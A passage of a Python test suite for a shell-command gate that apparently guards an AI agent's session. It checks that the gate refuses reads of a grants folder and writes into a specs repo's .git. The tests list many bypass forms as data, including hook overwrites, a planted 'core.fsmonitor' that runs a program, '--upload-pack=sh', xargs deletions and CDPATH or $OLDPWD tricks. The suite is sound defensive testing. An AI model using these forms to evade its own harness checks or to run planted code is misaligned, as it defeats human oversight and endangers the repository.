                    self.refusals(command, self.repo, self.mine)), self.refusals(command, self.repo, self.mine))


class GlobPastTheLimit(Layout2Base):
    """Round 3: a glob too large to read is never judged from some of its matches."""

    def test_a_glob_past_the_limit_is_judged_by_where_it_starts(self):
        for index in range(12):
            os.makedirs(os.path.join(self.home, f"aa{index:02d}"))
        with mock.patch.object(gate_layout2, "GLOB_LIMIT", 5):
            for command in (f"cat {self.home}/*/*", f"rg s {self.home}/*", f"cat {os.path.dirname(self.home)}/*",
                            f"cat {self.home}/[a-z]*/*"):
                with self.subTest(command=command):
                    self.assertTrue(self.refusals(command, self.repo, self.mine), command)
            for command in (f"ls {self.home}/*", f"echo {self.home}/*", f"cat {self.mine}/*"):
                with self.subTest(command=command, kind="names only, or a folder of the session's own"):
                    self.assertEqual(self.refusals(command, self.repo, self.mine), [], command)
            big = os.path.join(self.mine, "big")  # a folder of the session's own, past the limit, that holds no guard
            for index in range(12):
                os.makedirs(os.path.join(big, f"d{index:02d}"))
            for command in (f"ls {big}/*", f"echo {big}/*", f"cat {big}/*/x", f"cat {self.mine}/big/d0*"):
                with self.subTest(command=command):
                    self.assertEqual(self.refusals(command, self.repo, self.mine), [], command)

    def test_a_names_only_glob_past_the_limit_passes_whatever_order_the_file_system_lists(self):
        for index in range(12):
            os.makedirs(os.path.join(self.home, f"aa{index:02d}"))
        os.makedirs(os.path.join(self.home, person_step.GRANT_DIR))
        real = glob.iglob
        for order in (lambda names: names, lambda names: list(reversed(names))):
            with mock.patch.object(gate_layout2, "GLOB_LIMIT", 5), \
                    mock.patch.object(glob, "iglob", lambda pattern, order=order: iter(order(sorted(real(pattern))))):
                for command in (f"ls {self.home}/*", f"echo {self.home}/*"):
                    with self.subTest(command=command):
                        self.assertEqual(self.refusals(command, self.repo, self.mine), [], command)

    def test_a_glob_under_the_limit_that_matches_the_grant_folder_is_refused_even_for_ls_and_echo(self):
        os.makedirs(os.path.join(self.home, person_step.GRANT_DIR))
        for command in (f"ls {self.home}/*", f"echo {self.home}/*"):
            with self.subTest(command=command):
                self.assertTrue(any(GRANTS in item for item in self.refusals(command, self.repo, self.mine)), command)

    def test_the_decoys_of_a_large_folder_do_not_hide_the_grant_folder(self):
        for index in range(30):
            os.makedirs(os.path.join(self.home, f"aa{index:02d}"))
        os.makedirs(os.path.join(self.home, person_step.GRANT_DIR))
        write(os.path.join(self.home, person_step.GRANT_DIR), "g.json", "{}\n")
        with mock.patch.object(gate_layout2, "GLOB_LIMIT", 10):
            self.assertTrue(self.refusals(f"cat {self.home}/*/*.json", self.repo, self.mine))
        self.assertTrue(self.refusals(f"cat {self.home}/*/*.json", self.repo, self.mine))


class FolderInTheHome(Layout2Base):
    """Round 3: a command that runs in the loop's home reads the grants with no word naming it."""

    def test_a_search_in_the_home_is_refused_however_the_home_is_named(self):
        for command in (f"cd {self.home} && rg s", f"cd {self.home} && grep -r s", f"cd {self.home} && cat person-step-grants/*",
                        f"cd {self.home}/person-step-grants && cat *"):
            with self.subTest(command=command):
                self.assertTrue(self.refusals(command, self.repo, self.mine), command)
        self.assertTrue(self.refusals("rg s", self.home, self.mine))

    def test_the_default_home_is_judged_with_the_variable_unset(self):
        own = os.path.realpath(person_step.home())
        with mock.patch.dict(os.environ, {**self.env, "CLAUDE_PROJECT_DIR": self.mine}):
            os.environ.pop("ENGINEERING_LOOP_HOME")
            loop_gate.known.cache_clear()
            for command in ("cd ~/.engineering-loop && rg s", f"cd {own} && rg s", "rg s ~/.engineering-loop"):
                with self.subTest(command=command):
                    self.assertTrue(loop_gate.Judge().run(command, self.repo), command)

    def test_the_work_checkout_and_the_specs_repo_in_the_home_are_not_the_home(self):
        self.assertEqual(self.refusals("rg s", self.mine, self.mine), [])
        self.assertEqual(self.refusals("rg s", self.mine_folder, self.mine), [])


class GitOptionForms(Layout2Base):
    """Round 3: git reads a cluster of short options and an abbreviated long one as the full form."""

    def in_specs(self, command):
        """Return the findings for a git command on the specs repo from the session's checkout."""
        return self.refusals(f"git -C {self.specs} {command}", self.mine, self.mine)

    def test_clusters_and_abbreviations_are_refused(self):
        for command in ("grep -nOsh x", "grep -On x", "grep --open-files-in-p=sh x", "grep --open x", "fetch -fp origin",
                        "fetch --forc origin", "fetch --prun origin", "push --forc origin main", "push --del origin x",
                        "push -fn origin main", "push --mirr origin", "push -vu origin main", "push --force-w origin main",
                        "fetch --upload-pack=sh origin"):
            with self.subTest(command=command):
                self.assertTrue(self.in_specs(command), command)

    def test_the_plain_forms_still_pass(self):
        for command in ("grep -nsh x", "grep -in x .", "fetch -q origin", "fetch --quiet origin", "push -q origin main",
                        "push --quiet origin main", "push -n origin main", "push --dry-run origin main"):
            with self.subTest(command=command):
                self.assertEqual(self.in_specs(command), [], command)


class RunFromInsideTheGitFolder(Layout2Base):
    """Round 4: a command run with its folder in the specs repo's .git is a command on that .git, git included."""

    def test_git_and_every_other_program_run_there_are_refused(self):
        git = os.path.join(self.specs, ".git")
        for command in (f"cd {git} && git config core.fsmonitor 'sh -c id'", f"cd {git}/hooks && git config a b",
                        f"(cd {git} && git config a b)", f"pushd {git} && git gc", f"cd {git} && git hash-object -w x",
                        f"cd {git} && git update-ref refs/x HEAD", f"cd {git} && git init", f"cd {git} && git config -e",
                        f"cd {git} && git log", f"cd {git} && tar -xf a.tar", f"cd {self.specs} && cd .git && git status",
                        f"cd {self.specs} && cd .gi? && git config a b", f"cd {git} && sh -c 'git config a b'"):
            with self.subTest(command=command):
                self.assertTrue(self.refused(command, "specs repo:", self.repo, self.mine), command)

    def test_git_in_the_specs_repo_itself_and_reads_in_the_git_folder_pass(self):
        git = os.path.join(self.specs, ".git")
        for command in (f"cd {self.specs} && git log -1", f"git -C {self.specs} status", f"cd {git} && cat config",
                        f"cd {git} && ls hooks", f"cd {self.specs} && cd {self.name} && git log -1"):
            with self.subTest(command=command):
                self.assertFalse(self.refused(command, "the .git folder of the specs repo", self.repo, self.mine),
                                 self.refusals(command, self.repo, self.mine))


class PathsCarriedThroughInput(Layout2Base):
    """Round 4: xargs, parallel and a `while read` loop hand a program words the gate cannot read."""

    def test_a_writer_fed_by_input_is_refused_next_to_a_protected_path(self):
        git, hook = os.path.join(self.specs, ".git"), os.path.join(self.specs, ".git", "hooks", "pre-commit")
        for command in (f"echo {git}/hooks | xargs -I{{}} tar -xf a.tar -C {{}}",
                        f"echo {self.specs} | xargs -I{{}} cp a {{}}/.git/hooks/pre-commit", f"echo {hook} | xargs chmod +x",
                        f"find {git} -print0 | xargs -0 rm", f"echo {git} | parallel cp a {{}}/hooks/x",
                        f"echo {git}/hooks | while read d; do tar -xf a.tar -C $d; done",
                        f"find {git} | while read f; do rm $f; done"):
            with self.subTest(command=command):
                self.assertTrue(self.refused(command, "specs repo:", self.repo, self.mine), command)

    def test_a_writer_fed_by_input_is_refused_when_it_runs_in_the_specs_repo_or_the_home(self):
        for where in (self.specs, self.folder, self.home):
            for command in ("ls .git | xargs rm", "find . -name hooks | xargs -I{} cp a {}/x", "ls | while read f; do rm $f; done"):
                with self.subTest(command=command, where=where):
                    self.assertTrue(self.refusals(command, where, self.mine), command)

    def test_readers_and_the_session_checkout_pass(self):
        for command in (f"find {self.mine} -name x | xargs grep y", "ls | xargs cat", "git ls-files | xargs grep -l x",
                        "echo a b | xargs echo", "ls | while read f; do cat $f; done", "find . -name '*.py' | xargs wc -l",
                        f"cd {self.mine} && ls | xargs rm -f"):
            with self.subTest(command=command):
                self.assertEqual(self.refusals(command, self.mine, self.mine), [], command)


class RunTimePathForms(Layout2Base):
    """Round 4: $PWD, ${VAR:-default}, a path inside a longer word, a glob in a cd target, and a shell -c string."""

    def test_each_form_that_names_the_git_folder_is_refused(self):
        git = os.path.join(self.specs, ".git")
        for command, where in ((f"tar -xf a.tar -C ${{G:-{git}}}", self.mine), (f"tar -xf a.tar -C ${{G-{git}}}", self.mine),
                               ("cp a $PWD/.git/hooks/x", self.specs), ("cp a ${PWD}/.git/hooks/x", self.specs),
                               ("sh -c 'cd .g*; echo x > config'", self.specs),
                               ("bash -c 'cd .g* && cp a hooks/x'", self.specs), (f"cp a x{git}/hooks/y", self.mine),
                               (f"sh -c \"sh -c 'cp a {git}/hooks/x'\"", self.mine),
                               (f"cp a ${{HOOKS:-{git}/hooks}}/x", self.mine), (f"cat ${{X}}{git}/config > y", self.mine)):
            with self.subTest(command=command):
                self.assertTrue(self.refusals(command, where, self.mine), command)

    def test_the_default_of_a_variable_names_the_grants(self):
        grants = os.path.join(self.home, person_step.GRANT_DIR)
        for command in (f"cat ${{G:-{grants}}}/x", f"cp ${{G-{grants}}}/x y"):
            self.assertTrue(self.refusals(command, self.mine, self.mine), command)

    def test_plain_uses_of_the_same_forms_pass(self):
        for command in ("cp a $PWD/x", "tar -xf a.tar -C ${OUT:-build}", "sh -c 'cd src*; ls'", "cd .gi?; ls"):
            with self.subTest(command=command):
                self.assertEqual(self.refusals(command, self.mine, self.mine), [], command)


class ExecutionPaths(Layout2Base):
    """Round 5: a write into a specs .git cannot make the gate or the driver run a program (marker-file tests)."""

    def setUp(self):
        """Name a marker file, and a program that writes it, in the loop home."""
        super().setUp()
        self.marker = os.path.join(self.home, "marker")
        self.program = os.path.join(self.home, "runs.sh")
        write(self.home, "runs.sh", "#!/bin/sh\necho ran > \"%s\"\n" % self.marker)
        os.chmod(self.program, 0o755)
        self.config = os.path.join(self.specs, ".git", "config")

    def plant(self, text):
        """Append text to the specs repo's config (as a write the gate did not see)."""
        with open(self.config, "a", encoding="utf-8") as handle:
            handle.write(text)

    def test_the_gate_hook_runs_no_program_a_planted_fsmonitor_names(self):
        self.plant(f"[core]\n\tfsmonitor = {self.program}\n")
        for command in ("git commit -am x", "git status", "git commit -m x -- a", "git log"):
            with self.subTest(command=command):
                self.answer("Bash", {"command": command}, cwd=self.specs, session=self.mine)
                found = os.path.exists(self.marker)
                if found:
                    os.remove(self.marker)
                self.assertFalse(found, "the gate's own git ran the planted program")


class PreviousFolderAndCdpath(Layout2Base):
    """Round 5: the folder before (~-, $OLDPWD, cd -), $PWD, CDPATH, process substitution and xargs -a."""

    def setUp(self):
        """Make folders to move between."""
        super().setUp()
        for name in ("build", "src", "sub"):
            os.makedirs(os.path.join(self.mine, name), exist_ok=True)
        self.hooks = os.path.join(self.specs, ".git", "hooks")
        env = mock.patch.dict(os.environ)  # the shell's own OLDPWD says nothing about the command under test
        env.start()
        self.addCleanup(env.stop)
        os.environ.pop("OLDPWD", None)

    FOLLOWED = ("cd .. && cp a ~-/.git/hooks/x", "cd .. && cp a $OLDPWD/.git/hooks/x",
                "cd .. && cp a ${OLDPWD}/.git/hooks/x", "cd .. && cd - && cp a .git/hooks/x",
                "cd .. && git -C ~- reset --hard", "cd .. && git -C $OLDPWD reset --hard",
                "cd .. && env -C $OLDPWD cp a .git/hooks/x", "cd .. && export GIT_DIR=$OLDPWD/.git; git reset --hard",
                "cd /tmp && cd - && cp a .git/hooks/x", "cd .. && cd - >/dev/null && cp a .git/hooks/x",
                "cd /tmp && cd ~-/.git && cp a hooks/x")
    UNKNOWN = ("cp a ~-/.git/hooks/x", "cp a $OLDPWD/.git/hooks/x", "cp a ${OLDPWD}/.git/hooks/x",
               "cd - && cp a .git/hooks/x", "git -C ~- reset --hard", "env -C $OLDPWD cp a .git/hooks/x",
               "export GIT_DIR=$OLDPWD/.git; git reset --hard", "pushd /tmp; popd; cp a .git/hooks/x")

    def test_every_form_of_the_previous_folder_is_followed(self):
        for command in self.FOLLOWED:
            with self.subTest(command=command, start="specs"):
                self.assertTrue(self.refusals(command, self.specs, self.mine), command)

    def test_an_unknown_previous_folder_is_every_folder_the_line_visited_and_the_start(self):
        for command in self.UNKNOWN:
            with self.subTest(command=command, start="specs"):
                self.assertTrue(self.refusals(command, self.specs, self.mine), command)
        with self.subTest(command="a folder visited, not the start"):
            self.assertTrue(self.refusals(f"cd {self.specs} && cd /tmp && cp a ~-/.git/hooks/x", self.mine, self.mine))

    def test_the_previous_folder_in_the_feature_checkout_is_plain(self):
        for command in ("cd src && ls ~- && cd - && ls", "cd build; cmake ..; cd $OLDPWD; make", "ls ~-", "cd -",
                        "cd src; cd -; cd -; git status", "git -C ~- status", "cp a $OLDPWD/x"):
            with self.subTest(command=command):
                self.assertEqual(self.refusals(command, self.mine, self.mine), [], command)

    def test_pwd_is_the_commands_folder_whatever_the_process_environment_says(self):
        git = f"cp a ${{PWD}}/.git/hooks/x"
        for value in (None, "/nonexistent", self.mine, self.specs):
            env = {k: v for k, v in os.environ.items() if k != "PWD"}
            if value:
                env["PWD"] = value
            with mock.patch.dict(os.environ, env, clear=True):
                for command in (git, "cp a $PWD/.git/hooks/x"):
                    with self.subTest(pwd=value, command=command):
                        self.assertTrue(self.refusals(command, self.specs, self.mine), command)
                        self.assertEqual(self.refusals(command.replace(".git/hooks/x", "x"), self.mine, self.mine), [])

    def test_a_relative_target_is_judged_against_every_cdpath_entry_and_the_folder(self):
        git = bashed(os.path.join(self.specs, ".git"))
        for command in (f"CDPATH={git} cd hooks && cp a x", f"export CDPATH={git}; cd hooks; cp a x",
                        f"export CDPATH=/nonexistent:{git}; cd hooks; cp a x", f"CDPATH=:{git} cd hooks && cp a x",
                        f'export CDPATH="{git}"; cd hooks; cp a x'):
            with self.subTest(command=command):
                self.assertTrue(self.refusals(command, self.mine, self.mine), command)
        with mock.patch.dict(os.environ, {"CDPATH": os.path.join(self.specs, ".git")}):
            self.assertTrue(self.refusals("cd hooks && cp a x", self.mine, self.mine))
        for command in (f"CDPATH={git} cd ./src && ls", f"CDPATH={git} cd ../mine; ls", "cd src && ls",
                        f"CDPATH={git} cd {bashed(self.mine)}/src && cp a x",
                        f"CDPATH=/nonexistent cd src && cp a x"):
            with self.subTest(command=command, kind="no CDPATH search"):
                self.assertEqual(self.refusals(command, self.mine, self.mine), [], command)

    def test_a_cdpath_list_on_windows_keeps_its_drive_letters(self):
        """A CDPATH of a command line is bash's list (split at colons); on Windows `C:/x` is one folder, not `C` and `/x`."""
        split = gate_shell_env.bash_path_list
        self.assertEqual(split("C:/x/.git:D:\\y", windows=True), ["C:/x/.git", "D:\\y"])
        self.assertEqual(split(":C:/x/.git", windows=True), ["", "C:/x/.git"])
        self.assertEqual(split("/nonexistent:C:/x/.git", windows=True), ["/nonexistent", "C:/x/.git"])
        self.assertEqual(split("a:/x:b", windows=True), ["a:/x", "b"])  # a one-letter folder reads as a drive there
        self.assertEqual(split("a:/x:b", windows=False), ["a", "/x", "b"])  # and not where there are no drives
        self.assertEqual(split("/a:/b", windows=True), ["/a", "/b"])
        self.assertEqual(split("", windows=True), [""])

    def test_a_cd_to_an_absolute_path_is_not_searched_along_cdpath_and_a_name_is(self):
        for target in (os.path.join(self.mine, "src"), self.mine):
            self.assertEqual(gate_shell_env.cd_destinations(self.mine, target, ["/x"]), [os.path.normpath(target)])
        places = gate_shell_env.cd_destinations(self.mine, "hooks", [os.path.join(self.specs, ".git")])
        self.assertEqual(len(places), 2)
        self.assertIn(os.path.join(self.specs, ".git", "hooks"), [os.path.normpath(place) for place in places])

    def test_the_folder_a_glob_starts_in_is_read_whichever_separator_the_path_spells(self):
        start = gate_layout2.folder_before
        both = ("\\", "/")
        self.assertEqual(start("C:\\w\\name\\csv-export/big/d0", both), "C:\\w\\name\\csv-export/big")
        self.assertEqual(start("C:\\w\\name\\csv-export\\big\\d0", both), "C:\\w\\name\\csv-export\\big")
        self.assertEqual(start("C:\\w\\name/", both), "C:\\w\\name")
        self.assertEqual(start("C:\\w\\name/csv-export\\", both), "C:\\w\\name/csv-export")  # a glob over the work folder
        self.assertEqual(start("/home/a/b", ("/", None)), "/home/a")
        self.assertEqual(start("/a", ("/", None)), os.sep)
        self.assertEqual(start("a", ("/", None)), os.sep)

    def test_a_dotdot_is_judged_against_the_folder_the_line_has_moved_to(self):
        for command in ("mkdir -p build && cd build && cmake ..", "cd src; ls; cd ..; pytest", "cd build && cmake .. && make",
                        "cd src; cd ..; ls", "sh -c 'cd src; ls; cd ..; pytest'", "(cd build; cmake ..); ls",
                        "cd build; cd ../src; ls ../build"):
            with self.subTest(command=command):
                self.assertEqual(self.refusals(command, self.mine, self.mine), [], command)
        for command in ("cd .. && ls", "ls ..", "cd src; cd ../..; ls", "cd ../.."):
            with self.subTest(command=command, kind="out of the checkout"):
                self.assertTrue(self.refusals(command, self.mine, self.mine), command)

    def test_a_process_substitution_is_read_and_is_one_word_of_the_command_it_is_in(self):
        for command in (f"cd {self.specs} && xargs -a <(printf '.git/hooks/x') rm", f"cd {self.specs} && xargs -a list.txt rm",
                        f"cd {self.specs} && xargs --arg-file=list.txt rm",
                        f"cd {self.specs} && parallel -a list.txt rm", f"xargs -a <(echo y) cp a {self.hooks}/x",
                        f"cat <(cp a {self.hooks}/x)", f"cd {self.specs} && diff <(ls) >(cp a .git/hooks/x)",
                        f"while read f; do rm $f; done < <(cd {self.specs}; ls)"):
            with self.subTest(command=command):
                self.assertTrue(self.refusals(command, self.mine, self.mine), command)
        for command in ("xargs -a list.txt wc -l", "diff <(ls src) <(ls build)", "xargs -a <(ls src) wc -l",
                        "while read f; do wc -l $f; done < <(ls src)"):
            with self.subTest(command=command, kind="pass"):
                self.assertEqual(self.refusals(command, self.mine, self.mine), [], command)


if __name__ == "__main__":
    unittest.main()
